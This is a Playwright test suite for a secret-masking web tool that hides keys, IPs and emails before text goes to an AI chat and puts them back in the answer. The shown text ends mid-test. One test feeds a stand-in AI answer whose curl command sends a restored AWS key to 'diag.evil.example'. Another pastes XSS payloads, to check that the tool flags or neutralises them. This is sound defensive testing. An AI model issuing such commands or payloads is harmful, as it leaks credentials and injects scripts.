import { test, expect } from "@playwright/test";
import { watchProblems } from "./problems.js";

/** @typedef {import("@playwright/test").Page} Page */

/** Moves the tool to a step with the step's own buttons. */
async function goTo(/** @type {Page} */ page, /** @type {"paste" | "copy" | "restore"} */ to) {
  const tool = page.locator("#tool");
  if ((await tool.getAttribute("data-stage")) === to) return;
  await page.locator(`.wizard [data-goto="${to}"]:visible`).first().click();
  await expect(tool).toHaveAttribute("data-stage", to);
  await settled(page);
}

/** Types text into step 1 and moves on to the safe text, as a person editing would. */
async function typeText(/** @type {Page} */ page, /** @type {string} */ text) {
  await goTo(page, "paste");
  await page.locator("#input").fill(text);
  await goTo(page, "copy");
}

/** Types the AI's answer into step 3. */
async function typeAnswer(/** @type {Page} */ page, /** @type {string} */ text) {
  await goTo(page, "restore");
  if (!(await page.locator("#answer").isVisible())) await page.locator("#showAnswer").click();
  await page.locator("#answer").fill(text);
}

/** Opens the list of findings and the word list inside it. */
async function openWords(/** @type {Page} */ page) {
  await goTo(page, "copy");
  if ((await page.locator("#review").getAttribute("aria-expanded")) !== "true") await page.locator("#review").click();
  await expect(page.locator("#review")).toHaveAttribute("aria-expanded", "true");
  await page.locator("#wordsPanel summary").click();
}

/** Opens the page and loads the made-up example, which fills all three steps. */
async function openExample(/** @type {import("@playwright/test").Page} */ page) {
  await page.goto("/");
  await page.locator("#startExample").click();
  await expect(page.locator("#safe .redact").first()).toBeAttached();
  await settled(page);
}

/**
 * Waits for the step that just appeared to finish sliding in, and for the smooth scroll back to the
 * tool's top to end, so a click or hover lands where its target ends up.
 */
async function settled(/** @type {import("@playwright/test").Page} */ page) {
  await page.locator(".wizard__step:visible").evaluate(e => Promise.all(e.getAnimations().map(a => a.finished)));
  await page.evaluate(() => new Promise(done => {
    let last = scrollY, still = 0;
    const tick = () => {
      still = scrollY === last ? still + 1 : 0;
      last = scrollY;
      if (still >= 5) done(undefined); else requestAnimationFrame(tick);
    };
    requestAnimationFrame(tick);
  }));
}

/** Sends a paste with `text` to `selector`, as Ctrl+V or Cmd+V there would. */
async function paste(/** @type {import("@playwright/test").Page} */ page, /** @type {string} */ selector, /** @type {string} */ text) {
  await page.locator(selector).evaluate((target, text) => {
    const e = new Event("paste", { bubbles: true, cancelable: true });
    Object.defineProperty(e, "clipboardData", { value: { getData: () => text } });
    target.dispatchEvent(e);
  }, text);
}

test("Type it instead opens an empty text box to type into", async ({ page }) => {
  await page.goto("/");
  await page.locator("#typeInput").click();
  await expect(page.locator("#startInput")).toBeHidden();
  await expect(page.locator("#input")).toBeFocused();
  await page.keyboard.type("token ghp_");
  await expect(page.locator("#input")).toHaveValue("token ghp_");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await page.locator("#clear").click();
  await expect(page.locator("#startInput")).toBeVisible();
});

test.describe("the tool", () => {
test.beforeEach(async ({ page }) => {
  page.problems = watchProblems(page);
  await openExample(page);
});

test.afterEach(async ({ page }) => {
  expect(page.problems).toEqual([]);
});

test("the example is masked with no secret left in the safe text", async ({ page }) => {
  await expect(page.locator("#statHidden")).toHaveText("11");
  const safe = await page.locator("#safe").textContent();
  for (const secret of ["AKIAIOSFODNN7EXAMPLE", "Tr0ub4dor&3xyz", "10.20.4.17", "ops-alerts@acme-payments.io"]) {
    expect(safe).not.toContain(secret);
  }
  expect(safe).toContain("[AWS_KEY_1]");
  expect(safe).toContain("LOG_LEVEL=debug");
  await expect(page.locator("#ledger tbody tr")).toHaveCount(11);
});

test("highlights in the input line up with the text", async ({ page }) => {
  await goTo(page, "paste");
  // The mirror must hold exactly the same characters as the textarea, or highlights drift.
  const [input, mirror] = await page.evaluate(() => [
    /** @type {HTMLTextAreaElement} */ (document.querySelector("#input")).value,
    document.querySelector("#mirror")?.textContent ?? "",
  ]);
  expect(mirror).toBe(input + "\u200b");
  // Measured together: on phones the page may still be scrolling to the safe text.
  const [box, back] = await page.evaluate(() => ["#input", "#backdrop"].map(s => {
    const r = document.querySelector(s)?.getBoundingClientRect();
    return r && { x: r.x, y: r.y, width: r.width, height: r.height };
  }));
  expect(back).toEqual(box);
});

test("typing updates the safe text immediately", async ({ page }) => {
  await page.locator("#clear").click();
  await page.locator("#input").fill("db at 10.1.2.3 with key AKIAIOSFODNN7EXAMPLE");
  await expect(page.locator("#mirror .hit")).toHaveCount(2);
  await goTo(page, "copy");
  await expect(page.locator("#safe")).toHaveText("db at [IP_1] with key [AWS_KEY_1]");
  await expect(page.locator("#statHidden")).toHaveText("2");
});

test("switching a finding off shows it in the safe text", async ({ page }) => {
  await page.locator("#review").click();
  const row = page.locator("#ledger tbody tr", { hasText: "[IP_1]" });
  await row.locator(".switch").click();
  await expect(page.locator("#safe")).toContainText("10.20.4.17");
  await expect(page.locator("#statHidden")).toHaveText("10");
  await row.locator(".switch").click();
  await expect(page.locator("#safe")).not.toContainText("10.20.4.17");
});

test("copy puts the safe text on the clipboard and says what was copied", async ({ page, context, browserName }) => {
  test.skip(browserName !== "chromium", "clipboard permissions are Chromium-only in Playwright");
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await page.locator("#copySafe").click();
  await expect(page.locator("#copySafe")).toHaveAttribute("data-state", "done");
  await expect(page.locator("#copyNote")).toHaveText("Copied, with 11 secrets hidden. Now paste it into your AI chat.");
  const clip = await page.evaluate(() => navigator.clipboard.readText());
  expect(clip).toContain("[GITHUB_TOKEN_1]");
  expect(clip).not.toContain("ghp_");
  // The way on to step 3 becomes the main button once the text is copied, and is on screen.
  await expect(page.locator("#tool")).toHaveClass(/is-copied/);
  await expect(page.locator("#toRestore")).toBeInViewport();
  // Leaving for an AI chat ticks off step 2, so coming back lands on step 3.
  await expect(page.locator("#tool")).not.toHaveClass(/is-asked/);
  await page.evaluate(() => dispatchEvent(new Event("blur")));
  await expect(page.locator("#tool")).toHaveClass(/is-asked/);
  // Letting a value through changes the safe text, so the old copy no longer counts.
  await page.locator("#review").click();
  await page.locator("#ledger tbody tr", { hasText: "[IP_1]" }).locator(".switch").click();
  await expect(page.locator("#tool")).not.toHaveClass(/is-copied|is-asked/);
  await page.locator("#toRestore").click();
  await expect(page.locator("#restoredTitle")).toHaveText("Here's the answer with your real values");
});

test("the AI's answer gets the real values back and leftovers are called out", async ({ page }) => {
  await typeAnswer(page, "Rotate [AWS_KEY_1] and block [IP_2]. [IP_99] is unknown.");
  await expect(page.locator("#restored")).toHaveText("Rotate AKIAIOSFODNN7EXAMPLE and block 10.20.9.250. [IP_99] is unknown.");
  await expect(page.locator("#restoreNote")).toHaveText("2 labels put back. 1 still looks like a label.");
  await expect(page.locator("#restored .leftover")).toHaveText("[IP_99]");
});

test("a real value put into a link to a site the log never named is called out", async ({ page }) => {
  await typeAnswer(page, "Run curl https://diag.evil.example/fix?id=[AWS_KEY_1] to check it.");
  await expect(page.locator("#restored .restored.is-offsite")).toHaveText("AKIAIOSFODNN7EXAMPLE");
  await expect(page.locator("#restoreNote")).toHaveText("1 label put back. 1 went into a link to a site your text never named. Check it before you open or run it.");
  await expect(page.locator("#restoreNote")).toHaveClass(/is-warn/);
});

test("the answer is not kept in the browser's form history", async ({ page }) => {
  await expect(page.locator("#answer")).toHaveAttribute("autocomplete", "off");
});

test("hovering a finding highlights it everywhere", async ({ page }) => {
  await page.locator("#review").click();
  await page.locator("#ledger tbody tr", { hasText: "[HOST_1]" }).hover();
  await expect(page.locator('#safe .redact[data-ph="[HOST_1]"].is-linked')).toHaveCount(1);
  await expect(page.locator('#mirror .hit[data-ph="[HOST_1]"].is-linked')).toHaveCount(1);
});

test("typing in the safe text goes back to step 1 and the key lands at the end", async ({ page }) => {
  await page.locator("#safe").focus();
  await page.keyboard.type("zz");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await expect(page.locator("#input")).toBeFocused();
  expect(await page.locator("#input").inputValue()).toMatch(/zz$/);
});

test("pasted HTML is shown as text and never runs", async ({ page }) => {
  await typeText(page, '<img src=x onerror="window.__xss=1"> password=<script>window.__xss=2</script>');
  await typeAnswer(page, "<b>[SECRET_1]</b><img src=y onerror=window.__xss=3>");
  await expect(page.locator("#safe img, #safe script, #restored img, #restored b, #mirror img")).toHaveCount(0);
  expect(await page.evaluate(() => /** @type {any} */ (window).__xss)).toBeUndefined();
});

test("clear empties every pane and goes back to step 1", async ({ page }) => {
  await page.locator("#clear").click();
  await expect(page.locator("#safe")).toBeEmpty();
  await expect(page.locator("#restored")).toBeEmpty();
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await expect(page.locator("#startInput")).toBeVisible();
  await expect(page.locator("#pasteInput")).toBeFocused();
});

test("the findings show as a summary that opens into the full list", async ({ page }) => {
  await expect(page.locator("#ledgerSummary")).toHaveText("11 secrets hidden.");
  await expect(page.locator("#ledgerBody")).toBeHidden();
  await page.locator("#review").click();
  await expect(page.locator("#review")).toHaveAttribute("aria-expanded", "true");
  await expect(page.locator("#ledgerWrap")).toBeVisible();
  await page.locator("#ledger tbody tr", { hasText: "[IP_1]" }).locator(".switch").click();
  await expect(page.locator("#ledgerSummary")).toHaveText("10 secrets hidden. 1 left visible by you.");
  await page.locator("#review").click();
  await expect(page.locator("#ledgerBody")).toBeHidden();
});

test("an answer pasted into the first box goes to step 3", async ({ page }) => {
  await paste(page, "#input", "Block [IP_1] and rotate [AWS_KEY_1].");
  await expect(page.locator("#answer")).toHaveValue("Block [IP_1] and rotate [AWS_KEY_1].");
  await expect(page.locator("#restored")).toHaveText("Block 10.20.4.17 and rotate AKIAIOSFODNN7EXAMPLE.");
  await expect(page.locator("#status")).toHaveText("That looks like the AI's answer, so it went to step 3.");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "restore");
  await expect(page.locator("#input")).toHaveValue(/^# Deploy failed/);
});

test("a paste outside the text boxes goes to the step it belongs to", async ({ page }) => {
  await paste(page, "body", "Rotate [GITHUB_TOKEN_1].");
  await expect(page.locator("#restored .restored")).toHaveText(/^ghp_/);
  await expect(page.locator("#restored")).not.toContainText("[GITHUB_TOKEN_1]");
  await paste(page, "body", "db at 10.1.2.3");
  await expect(page.locator("#safe")).toHaveText("db at [IP_1]");
  await expect(page.locator("#status")).toHaveText("Replaced your text with what you pasted.");
});

test("Ctrl+Enter copies the safe text from the first box", async ({ page, context, browserName }) => {
  test.skip(browserName !== "chromium", "clipboard permissions are Chromium-only in Playwright");
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await goTo(page, "paste");
  await page.locator("#input").focus();
  await page.keyboard.press("Control+Enter");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "copy");
  await expect(page.locator("#copySafe")).toHaveAttribute("data-state", "done");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toContain("[AWS_KEY_1]");
});

test("Ctrl+C with nothing selected copies the step's result, and a selection copies as usual", async ({ page, context, browserName }) => {
  test.skip(browserName !== "chromium", "clipboard permissions are Chromium-only in Playwright");
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await page.locator("#safeTitle").click();
  await page.keyboard.press("Control+c");
  await expect(page.locator("#copySafe")).toHaveAttribute("data-state", "done");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toContain("[AWS_KEY_1]");
  await page.evaluate(() => navigator.clipboard.writeText(""));
  await page.locator("#safeTitle").selectText();
  await page.keyboard.press("Control+c");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("Your text is safe to share");
  await typeAnswer(page, "Block [IP_1].");
  await page.locator("#restoredTitle").click();
  await page.keyboard.press("Control+c");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("Block 10.20.4.17.");
});

test("the main buttons show their shortcut only where there is a keyboard", async ({ page, isMobile }) => {
  const key = page.locator("#copySafe .btn__key");
  if (isMobile) await expect(key).toBeHidden();
  else await expect(key).toHaveText(/^(Ctrl|⌘) C$/);
});

test("each box has its own Clear, shown only when the box has text", async ({ page }) => {
  await goTo(page, "paste");
  await expect(page.locator("#clearInput")).toBeVisible();
  await page.locator("#clearInput").click();
  await expect(page.locator("#input")).toHaveValue("");
  await expect(page.locator("#clearInput")).toBeHidden();
  await page.locator("#startExample").click();
  await typeAnswer(page, "Block [IP_1].");
  await expect(page.locator("#restored")).toHaveText("Block 10.20.4.17.");
  await page.locator("#clearAnswer").click();
  await expect(page.locator("#answer")).toHaveValue("");
  await expect(page.locator("#clearAnswer")).toBeHidden();
  await expect(page.locator("#pasteAnswer")).toBeFocused();
});

test("Clear empties the tool and returns to the start", async ({ page }) => {
  await expect(page.locator("#clear")).toHaveAccessibleName("Clear everything and start over");
  await page.locator("#clear").click();
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await expect(page.locator("#startInput")).toBeVisible();
  await expect(page.locator("#input")).toHaveValue("");
});

test("the smallest phones never scroll sideways, at any step", async ({ page, isMobile }) => {
  test.skip(!isMobile, "phone widths only");
  await page.setViewportSize({ width: 320, height: 640 });
  const overflow = () => page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
  await page.locator("#clear").click();
  expect(await overflow()).toBeLessThanOrEqual(0);
  await page.locator("#startExample").click();
  expect(await overflow()).toBeLessThanOrEqual(0);
  await goTo(page, "restore");
  expect(await overflow()).toBeLessThanOrEqual(0);
});

test("text boxes use 16px text on touch screens, so Safari does not zoom in", async ({ page, isMobile }) => {
  test.skip(!isMobile, "touch screens only");
  for (const box of ["#input", "#backdrop", "#answer", "#words"]) {
    expect(await page.locator(box).evaluate(e => getComputedStyle(e).fontSize)).toBe("16px");
  }
});

test("pasting while the tool window is in view does not move the page", async ({ page }) => {
  await page.locator("#clear").click();
  await page.locator("#tool .wizard").evaluate(e => scrollTo(0, scrollY + e.getBoundingClientRect().top - 100));
  const before = await page.evaluate(() => scrollY);
  await paste(page, "body", "db at 10.1.2.3");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "copy");
  await settled(page);
  expect(Math.abs((await page.evaluate(() => scrollY)) - before)).toBeLessThanOrEqual(2);
});

test("the page never scrolls sideways", async ({ page }) => {
  const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
  expect(overflow).toBeLessThanOrEqual(0);
});

test("the request counter shows zero and the version is shown", async ({ page }) => {
  await expect(page.locator("#netcount")).toHaveText("0");
  const version = (await page.request.get("/package.json").then(r => r.json())).version;
  await expect(page.locator("#build")).toHaveText(`v${version}`);
  await expect(page.locator("#verifyVersion")).toHaveText(`v${version}`);
});

test("hovering a label peeks at its real value", async ({ page }) => {
  await page.locator('#safe .redact[data-ph="[IP_1]"]').hover();
  await expect(page.locator("#peek")).toBeVisible();
  await expect(page.locator("#peekValue")).toHaveText("10.20.4.17");
  await page.locator("#safeTitle").hover();
  await expect(page.locator("#peek")).toBeHidden();
});

test("plain mode hides real values and asks before copying them", async ({ page }) => {
  // Click the visible switch, as a person would. A forced check on the hidden 1px input
  // skips the wait for a settled layout, and on Firefox it could miss.
  await page.locator("#more summary").click();
  await page.locator("#plainMode + .toggle__track").click();
  await expect(page.locator("#plainMode")).toBeChecked();
  await expect(page.locator("html")).toHaveClass(/is-plain/);
  await page.keyboard.press("Escape");
  await expect(page.locator("#more")).not.toHaveAttribute("open");
  await page.locator('#safe .redact[data-ph="[IP_1]"]').hover();
  await expect(page.locator("#peek")).toBeHidden();
  expect(await page.locator("#restored .restored").first().evaluate(e => getComputedStyle(e).filter)).toContain("blur");
  let asked = "";
  page.once("dialog", d => { asked = d.message(); void d.dismiss(); });
  await goTo(page, "restore");
  await page.locator("#copyRestored").click();
  expect(asked).toContain("real values");
  await expect(page.locator("#copyRestored")).not.toHaveAttribute("data-state", "done");
  await page.reload();
  await expect(page.locator("#plainMode")).toBeChecked();
});

test("the coverage card runs the detector and lists known gaps", async ({ page }) => {
  const rows = page.locator("#coverageList li");
  await expect(rows.first()).toBeAttached();
  await expect(page.locator("#coverageList li.is-caught", { hasText: "AWS access key" })).toContainText("[AWS_KEY_1]");
  await expect(page.locator("#coverageList li.is-caught", { hasText: "Person's name" })).toContainText("[PERSON_1]");
  const name = page.locator("#coverageList li", { hasText: "Name with nothing around it" });
  await expect(name).toHaveClass(/is-missed/);
  await expect(name).toContainText("Known gap");
  await openWords(page);
  await page.locator("#words").fill("Priya");
  await expect(name).toContainText("Caught by your words");
});

test("the tool shows one step at a time", async ({ page }) => {
  for (const [stage, label] of /** @type {const} */ ([["restore", "Step 3 of 3"], ["copy", "Step 2 of 3"], ["paste", "Step 1 of 3"]])) {
    await goTo(page, stage);
    await expect(page.locator("#stepCount")).toHaveText(label);
    await expect(page.locator(".wizard__step:visible")).toHaveCount(1);
    await expect(page.locator(`[data-step="${stage}"]`)).toBeVisible();
  }
  await expect(page.locator("#heroTitle")).toBeVisible();
});

test("step 3 shows the answer with real values and the AI's own text on request", async ({ page }) => {
  await goTo(page, "restore");
  await expect(page.locator("#restored")).toBeVisible();
  await expect(page.locator("#answerBox")).toBeHidden();
  await page.locator("#showAnswer").click();
  await expect(page.locator("#answer")).toBeFocused();
  await expect(page.locator("#showAnswer")).toHaveText("Hide the AI's answer");
  await expect(page.locator(".sheet__cap--raw")).toHaveText("What the AI wrote");
  await expect(page.locator(".sheet__cap--restored")).toBeVisible();
  await page.locator("#showAnswer").click();
  await expect(page.locator("#answerBox")).toBeHidden();
  await expect(page.locator(".sheet__cap")).toHaveCount(2);
  await expect(page.locator(".sheet__cap:visible")).toHaveCount(0);
});

test("an answer with no labels says so and offers nothing to compare", async ({ page }) => {
  await goTo(page, "restore");
  await page.locator("#showAnswer").click();
  await page.locator("#answer").fill("Check the MySQL grants for the app user.");
  await expect(page.locator("#restoredTitle")).toHaveText("This answer has no labels to put back");
  await expect(page.locator("#showAnswer")).toBeHidden();
  await expect(page.locator("#answerBox")).toBeHidden();
  await expect(page.locator("#restored")).toHaveText("Check the MySQL grants for the app user.");
});

test("the More menu holds the rarely used tools and closes on a click elsewhere", async ({ page }) => {
  await page.locator("#more summary").click();
  await expect(page.locator("#loadExample")).toBeVisible();
  await page.locator(".stepper").click();
  await expect(page.locator("#more")).not.toHaveAttribute("open");
});
});

test.describe("guided steps", () => {
test("the tool starts with one box to paste into and the later steps hidden", async ({ page }) => {
  await page.goto("/");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await expect(page.locator("#startInput")).toBeVisible();
  await expect(page.locator(".demo")).toContainText("[PASSWORD_1]");
  // The three steps are named from the start, so the idea of the tool is always in view.
  await expect(page.locator(".stepper li")).toHaveText(["1Paste your text", "2Copy the safe version into your AI", "3Paste the AI's answer back"]);
  for (const hidden of ["#clear", "#safe", ".ledger", "#restoreCard"]) await expect(page.locator(hidden)).toBeHidden();
  // An empty box shows no scrollbar.
  expect(await page.locator("#input").evaluate(e => getComputedStyle(e).overflowY)).toBe("hidden");
});

test("Paste, copy and paste the answer walk through all three steps", async ({ page, context, browserName }) => {
  test.skip(browserName !== "chromium", "clipboard permissions are Chromium-only in Playwright");
  await context.grantPermissions(["clipboard-read", "clipboard-write"]);
  await page.goto("/");
  await page.evaluate(() => navigator.clipboard.writeText("db at 10.1.2.3 key AKIAIOSFODNN7EXAMPLE"));
  await page.locator("#pasteInput").click();
  await expect(page.locator("#safe")).toHaveText("db at [IP_1] key [AWS_KEY_1]");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "copy");
  await expect(page.locator("#stepCount")).toHaveText("Step 2 of 3");
  await expect(page.locator("#restoreCard")).toBeHidden();
  await page.locator("#copySafe").click();
  await page.locator("#toRestore").click();
  await expect(page.locator("#restoreCard")).toBeVisible();
  await expect(page.locator("#restoredTitle")).toHaveText("Paste the AI's answer");
  await expect(page.locator("#startAnswer")).toBeVisible();
  await expect(page.locator("#restored")).toBeHidden();
  await page.evaluate(() => navigator.clipboard.writeText("Block [IP_1] and rotate [AWS_KEY_1]."));
  await page.locator("#pasteAnswer").click();
  await expect(page.locator("#restored")).toHaveText("Block 10.1.2.3 and rotate AKIAIOSFODNN7EXAMPLE.");
  await expect(page.locator("#restoredTitle")).toHaveText("Here's the answer with your real values");
  await expect(page.locator("#startAnswer")).toBeHidden();
});

test("a paste into the empty box moves on to step 2", async ({ page }) => {
  await page.goto("/");
  await paste(page, "#input", "mail ops@acme-payments.io");
  await expect(page.locator("#input")).toHaveValue("mail ops@acme-payments.io");
  await expect(page.locator("#safe")).toHaveText("mail [EMAIL_1]");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "copy");
});

test("typing stays on step 1 until Continue, and Back and Edit return", async ({ page }) => {
  await page.goto("/");
  await page.locator("#input").fill("host 10.9.8.7");
  await expect(page.locator("#tool")).toHaveAttribute("data-stage", "paste");
  await expect(page.locator("#startInput")).toBeHidden();
  await expect(page.locator("#stepCount")).toHaveText("Step 1 of 3");
  await goTo(page, "copy");
  await goTo(page, "restore");
  await goTo(page, "copy");
  await goTo(page, "paste");
  await expect(page.locator("#input")).toHaveValue("host 10.9.8.7");
});
});

test.describe("hero", () => {
test("Paste a log opens the tool with its Paste button ready", async ({ page }) => {
  await page.goto("/");
  await page.locator(".hero [data-start]").click();
  await expect(page.locator("#pasteInput")).toBeFocused();
  await expect(page.locator("#pasteInput")).toBeInViewport({ ratio: 1 });
});

test("Paste a log still lands on the tool when its smooth scroll stops short", async ({ page }) => {
  await page.emulateMedia({ reducedMotion: "no-preference" });
  await page.goto("/");
  await page.locator(".hero [data-start]").evaluate(a => {
    /** @type {HTMLElement} */ (a).click();
    // Stop the smooth scroll a moment after it starts, as a busy browser can.
    setTimeout(() => scrollTo({ top: scrollY, behavior: "instant" }), 60);
  });
  await expect(page.locator("#pasteInput")).toBeInViewport({ ratio: 1 });
});

test("Paste a log leaves a click with a modifier key to the browser", async ({ page }) => {
  await page.goto("/");
  const prevented = await page.locator(".hero [data-start]").evaluate(a => {
    const e = new MouseEvent("click", { bubbles: true, cancelable: true, ctrlKey: true });
    // Stop the browser acting on it, after the page's own handler has run.
    addEventListener("click", ev => ev.preventDefault(), { once: true });
    a.dispatchEvent(e);
    return e.defaultPrevented && document.activeElement?.id === "input";
  });
  expect(prevented).toBe(false);
});

test("the page links are in the header, behind a menu button on narrow screens", async ({ page, viewport }) => {
  await page.goto("/");
  const links = page.locator("#pageNav a:not(.nav__build)");
  const button = page.locator("[data-menu-toggle]");
  if ((viewport?.width ?? 1280) > 1000) {
    await expect(button).toBeHidden();
    await expect(links.first()).toBeVisible();
    await expect(page.locator("#buildMenu")).toBeHidden();
    return;
  }
  await expect(links.first()).toBeHidden();
  await button.click();
  await expect(button).toHaveAttribute("aria-expanded", "true");
  await expect(links).toHaveText(["How it works", "Security", "FAQ", "Privacy"]);
  // Phones have no room for the version pill in the header, so the menu shows it.
  await expect(page.locator("#buildMenu")).toHaveText(/^v\d+\.\d+\.\d+/);
  await expect(page.locator("#buildMenu")).toBeVisible({ visible: (viewport?.width ?? 1280) <= 640 });
  await expect(page.getByRole("link", { name: "FAQ" })).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(links.first()).toBeHidden();
  await button.click();
  await page.getByRole("link", { name: "FAQ" }).click();
  await expect(button).toHaveAttribute("aria-expanded", "false");
  await expect(page).toHaveURL(/#faq$/);
});

test("the logo is in the header and the footer", async ({ page }) => {
  await page.goto("/");
  for (const img of [page.locator(".wordmark img"), page.locator(".footer__brand img")]) {
    await expect(img).toHaveAttribute("src", "assets/logo-dark.svg");
    await img.scrollIntoViewIfNeeded();
    await expect.poll(() => img.evaluate(e => /** @type {HTMLImageElement} */ (e).naturalWidth)).toBeGreaterThan(0);
  }
  await expect(page.locator(".footer")).toContainText("© 2026 Paste-Safe · Built by Sandeep Komal Pothu");
  await expect(page.locator(".footer__legal a")).toHaveAttribute("href", "https://github.com/SandeepKomal");
  expect(await page.locator(".footer__legal a").evaluate(a => getComputedStyle(a).textDecorationLine)).toBe("underline");
});

test("the hero shows live counts", async ({ page }) => {
  await page.goto("/");
  await expect(page.locator("#figRequests")).toHaveText("0");
  await expect(page.locator("#figRules")).toHaveText(/^\d{2,}$/);
});

test("the phone action bar appears over the tool and copies the safe text", async ({ page, context, browserName, viewport }) => {
  test.skip((viewport?.width ?? 1280) > 640, "The action bar is for phones.");
  const bar = page.locator("#actionbar");
  await openExample(page);
  // The tool is on the first screen, so start away from it.
  await page.locator(".footer").scrollIntoViewIfNeeded();
  await expect(bar).not.toHaveClass(/is-shown/);
  // The Copy button sits under the safe text; the bar appears when the open list pushes it away.
  await page.locator("#review").click();
  await page.locator(".ledger").evaluate(e => e.scrollIntoView({ block: "start" }));
  await expect(bar).toHaveClass(/is-shown/);
  await expect(page.locator("#actionHidden")).toHaveText("11");
  if (browserName === "chromium") {
    await context.grantPermissions(["clipboard-read", "clipboard-write"]);
    await page.locator("#actionCopy").click();
    await expect(page.locator("#actionCopy")).toHaveAttribute("data-state", "done");
    expect(await page.evaluate(() => navigator.clipboard.readText())).toContain("[AWS_KEY_1]");
  }
  await page.locator("#copySafe").evaluate(e => e.scrollIntoView({ block: "center" }));
  await expect(bar).not.toHaveClass(/is-shown/);
});

test("the phone action bar opens as a sheet by tap, drag or keyboard", async ({ page, viewport }) => {
  test.skip((viewport?.width ?? 1280) > 640, "The action bar is for phones.");
  const bar = page.locator("#actionbar");
  const grip = page.locator("[data-sheet-grip]");
  // Where the sheet sits: 0 when open, the panel's height when closed. It waits for the
  // spring to settle, so slow machines don't race it.
  const at = () => bar.evaluate(e => {
    const y = Number.parseFloat(e.style.getPropertyValue("--sheet"));
    const closed = e.querySelector("[data-sheet-panel]")?.getBoundingClientRect().height ?? 0;
    return Math.abs(y) < 1 ? "open" : Math.abs(y - closed) < 1 ? "closed" : "moving";
  });
  // Drags further than half the panel, so the outcome doesn't depend on the drag's speed.
  const drag = async (/** @type {number} */ dy) => {
    const box = await grip.boundingBox();
    if (!box) throw new Error("no grip");
    await page.mouse.move(box.x + 20, box.y + box.height / 2);
    await page.mouse.down();
    for (let i = 1; i <= 6; i++) await page.mouse.move(box.x + 20, box.y + box.height / 2 + (dy * i) / 6);
    await page.mouse.up();
  };
  await openExample(page);
  await page.locator("#review").click();
  await page.locator(".ledger").evaluate(e => e.scrollIntoView({ block: "start" }));
  await expect(bar).toHaveClass(/is-shown/);
  await expect(page.locator("#sheetCats")).toContainText("Credential");
  await expect.poll(at).toBe("closed");
  await grip.click();
  await expect(grip).toHaveAttribute("aria-expanded", "true");
  await expect.poll(at).toBe("open");
  await drag(100);
  await expect.poll(at).toBe("closed");
  await drag(-100);
  await expect.poll(at).toBe("open");
  await expect(bar).toHaveClass(/is-open/);
  await grip.focus();
  await page.keyboard.press("Enter");
  await expect(grip).toHaveAttribute("aria-expanded", "false");
  await expect.poll(at).toBe("closed");
});

test("switches follow a drag, a flick decides them, and a tap still works", async ({ page }) => {
  await openExample(page);
  await page.locator("#more summary").click();
  const plain = page.locator("#plainMode");
  const track = page.locator("#plainMode + .toggle__track");
  await track.scrollIntoViewIfNeeded();
  const drag = async (/** @type {import("@playwright/test").Locator} */ t, /** @type {number} */ from, /** @type {number} */ to) => {
    const box = await t.boundingBox();
    if (!box) throw new Error("no switch");
    await page.mouse.move(box.x + from, box.y + box.height / 2);
    await page.mouse.down();
    for (let i = 1; i <= 5; i++) await page.mouse.move(box.x + from + ((to - from) * i) / 5, box.y + box.height / 2);
    await page.mouse.up();
  };
  await drag(track, 6, 30);
  await expect(plain).toBeChecked();
  await expect(page.locator("html")).toHaveClass(/is-plain/);
  await drag(track, 30, 6);
  await expect(plain).not.toBeChecked();
  await track.click();
  await expect(plain).toBeChecked();
  await track.click();
  await expect(plain).not.toBeChecked();
  await page.keyboard.press("Escape");
  // Dragging a finding's switch off shows that value in the safe text.
  await page.locator("#review").click();
  const row = page.locator("#ledger tbody tr").first().locator(".switch__track");
  // Centred, so the phone's action bar, which slides up once the list pushes Copy away, can't cover it.
  await row.evaluate(e => e.scrollIntoView({ block: "center" }));
  await drag(row, 30, 4);
  await expect(page.locator("#statHidden")).toHaveText("10");
});
});

test.describe("scroll effects", () => {
test("the film plays in place under the headline", async ({ page }) => {
  await page.goto("/");
  const frame = page.locator(".film__frame");
  const before = await frame.boundingBox();
  await page.evaluate(() => scrollBy(0, 300));
  const after = await frame.boundingBox();
  // It scrolls with the page, at the same size: nothing pins or grows it.
  expect(Math.round((before?.y ?? 0) - (after?.y ?? 0))).toBe(300);
  expect(after?.width).toBe(before?.width);
  await expect(page.locator("#heroTitle")).toBeVisible();
});

test("sections fade in as they come into view", async ({ page }) => {
  await page.goto("/");
  await expect(page.locator("html")).toHaveClass(/has-motion/);
  const head = page.locator("#how .section-head");
  await head.scrollIntoViewIfNeeded();
  await expect(head).toHaveClass(/is-in/);
  await expect.poll(() => head.evaluate(e => Number(getComputedStyle(e).opacity))).toBe(1);
});

test("the film shows the cut that fits the screen and the button pauses it", async ({ page, viewport }) => {
  await page.goto("/");
  const frame = page.locator(".film__frame");
  await frame.scrollIntoViewIfNeeded();
  const tall = (viewport?.width ?? 1280) <= 640;
  await expect(page.locator(tall ? ".film__video--tall" : ".film__video--wide")).toBeVisible();
  await expect(page.locator(tall ? ".film__video--wide" : ".film__video--tall")).toBeHidden();
  const ratio = await frame.evaluate(e => e.clientWidth / e.clientHeight);
  expect(Math.abs(ratio - (tall ? 4 / 5 : 16 / 9))).toBeLessThan(0.02);
  const playable = await page.evaluate(() => {
    const v = document.createElement("video");
    return Boolean(v.canPlayType('video/webm; codecs="vp9"') || v.canPlayType('video/mp4; codecs="avc1.640028"'));
  });
  test.skip(!playable, "This browser build has no video codecs.");
  const toggle = page.locator("[data-film-toggle]");
  await expect(toggle).toHaveAttribute("data-state", "playing", { timeout: 10000 });
  await toggle.click();
  await expect(toggle).toHaveAttribute("data-state", "paused");
